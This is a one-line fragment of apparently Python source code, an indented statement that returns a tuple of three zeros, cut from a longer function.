            return (0, 0, 0)
